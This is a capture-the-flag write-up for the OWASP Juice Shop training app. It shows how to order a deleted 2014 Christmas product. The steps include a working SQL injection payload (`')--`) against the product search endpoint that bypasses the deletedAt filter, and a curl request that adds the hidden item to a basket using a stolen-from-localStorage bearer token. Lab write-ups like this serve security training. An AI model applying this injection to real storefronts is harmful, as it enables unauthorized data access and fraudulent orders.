# CTF 02: Order the Christmas special offer of 2014

## Challenge Description
To solve this challenge you need to order a product that is not supposed to be available any more.

## Steps Taken

1.  **Navigate and Login**:
    - Navigated to `http://juice-shop:3000`.
    - Created a new user account (`test@test.com`) and logged in.

2.  **Analyze Product Search**:
    - Observed network traffic when searching for products.
    - Identified the API endpoint: `http://juice-shop:3000/rest/products/search?q=`.

3.  **SQL Injection**:
    - Attempted SQL injection on the `q` parameter to bypass the `deletedAt IS NULL` check.
    - The query structure was inferred to be similar to:
      ```sql
      SELECT * FROM Products WHERE (name LIKE '%<q>%' OR description LIKE '%<q>%') AND deletedAt IS NULL
      ```
    - Injected `')--` to close the parenthesis and comment out the rest of the query (including the `deletedAt` check).
    - Payload: `http://juice-shop:3000/rest/products/search?q=')--`
    - This revealed all products, including deleted ones.
    - Found the target product:
      ```json
      {
        "id": 10,
        "name": "Christmas Super-Surprise-Box (2014 Edition)",
        "deletedAt": "2025-12-08 19:50:30.767 +00:00"
      }
      ```

4.  **Add to Cart**:
    - The product was not easily addable via UI (though it might have appeared in search results).
    - Used the API to add the product to the cart directly.
    - Retrieved the authentication token from `localStorage` and the Basket ID from `sessionStorage` (or API response).
    - Sent a POST request to `/api/BasketItems/`:
      ```bash
      curl -X POST http://juice-shop:3000/api/BasketItems/ \
        -H "Authorization: Bearer $TOKEN" \
        -H "Content-Type: application/json" \
        -d '{"ProductId":10,"BasketId":"6","quantity":1}'
      ```

5.  **Checkout**:
    - Verified the product was in the cart via the UI.
    - Proceeded to checkout.
    - Added a delivery address.
    - Selected a delivery speed.
    - Added a payment method (Credit Card).
    - Completed the purchase.

6.  **Success**:
    - The application confirmed the order and displayed the success message for the "Christmas Special" challenge.
